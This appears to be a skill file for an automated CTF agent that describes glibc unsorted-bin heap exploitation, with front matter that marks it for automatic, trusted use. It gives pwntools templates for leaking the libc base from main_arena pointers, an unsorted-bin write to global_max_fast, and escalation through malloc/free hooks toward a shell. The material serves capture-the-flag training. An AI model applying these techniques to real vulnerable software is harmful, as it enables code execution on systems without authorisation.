---
id: gap-pwn-unsorted-bin
name: Unsorted bin leak and attack
description: Leak libc through unsorted-bin fd/bk pointers and perform the classic unsorted-bin write where the glibc version allows it.
category: pwn
triggers: [unsorted bin, heap, libc leak, main_arena, malloc, uaf]
tools: [pwntools, gdb, checksec]
artifacts: []
requires: [attachment]
auto: true
trusted: true
priority: 78
network: false
validation: authored
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview, challenge-metasploit-b4e916]
references: [skill:pwn-category-overview, skill:challenge-metasploit-b4e916]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Unsorted bin leak and attack

## Steps

### 1. Confirm glibc and the heap primitive

```bash
checksec --file="{attachment}"
ldd "{attachment}" 2>/dev/null | head
strings -a "{attachment}" | grep -i 'glibc' | head
```

You need a UAF, overflow into a freed chunk's `fd`/`bk`, or an arbitrary read after free.

### 2. Leak libc from the unsorted bin

Free a chunk larger than the tcache max (or fill tcache first) so it lands in the unsorted bin. Its `fd`/`bk` point into `main_arena`. Read them through the UAF.

```python
from pwn import *
context.binary = elf = ELF("{attachment}")
libc = ELF("<libc.so.6>")
slack = 0x<main_arena_offset>  # offset of main_arena from libc base
# read leak from the freed chunk
leak = u64(io.recv(6).ljust(8, b"\\x00"))
libc.address = leak - slack
log.success(f"libc base {hex(libc.address)}")
```

The exact offset depends on the glibc build; get it from the provided libc (`main_arena` symbol) rather than guessing.

### 3. Classic unsorted-bin write (older glibc)

For glibc before the 2.29 consistency checks, overwrite the freed chunk's `bk` with `target - 0x10`. The next malloc writes a `main_arena` pointer to `target`.

```python
target = elf.sym["global_max_fast"]  # or another writable global
payload = p64(0) + p64(target - 0x10)
edit(freed_idx, payload)
malloc(<size>)  # triggers the write
```

On glibc >= 2.29 this is checked; use the leak plus tcache poisoning, large-bin attack, or House of Botcake instead.

### 4. Verify and escalate

```bash
gdb -q "{attachment}" -ex 'b malloc' -ex run
```

Confirm the target changed, then use the libc base for `__free_hook`/`__malloc_hook` (older) or a `system` GOT/exit path.

## Expected

A libc base leak and, where the version allows, an arbitrary write that leads to a shell.
